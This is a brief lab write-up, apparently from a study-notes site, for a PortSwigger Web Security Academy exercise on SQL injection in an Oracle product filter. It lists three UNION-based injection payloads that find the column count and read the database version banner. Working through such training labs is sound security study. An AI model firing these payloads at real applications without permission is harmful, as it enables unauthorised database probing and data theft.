---
title: "Oracle DBMS Version Detection | PortSwigger"
description: >-
  Oracle DBMS Version Detection notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Oracle DBMS Version Detection

### SQL Injection Attack, Querying the Database Type and Version on Oracle

{% embed URL="https://portswigger.net/web-security/SQL-injection/examining-the-database/lab-querying-database-version-oracle" %}

This lab contains a SQL injection vulnerability in the product category filter. You can use a UNION attack to retrieve the results from an injected query.

To solve the lab, display the database version string.

<pre class="language-SQL"><code class="lang-SQL">' order by 2-- -
' union select '1','2' from dual-- -
<strong>' union select 'hello',banner from v$version-- -
</strong></code></pre>
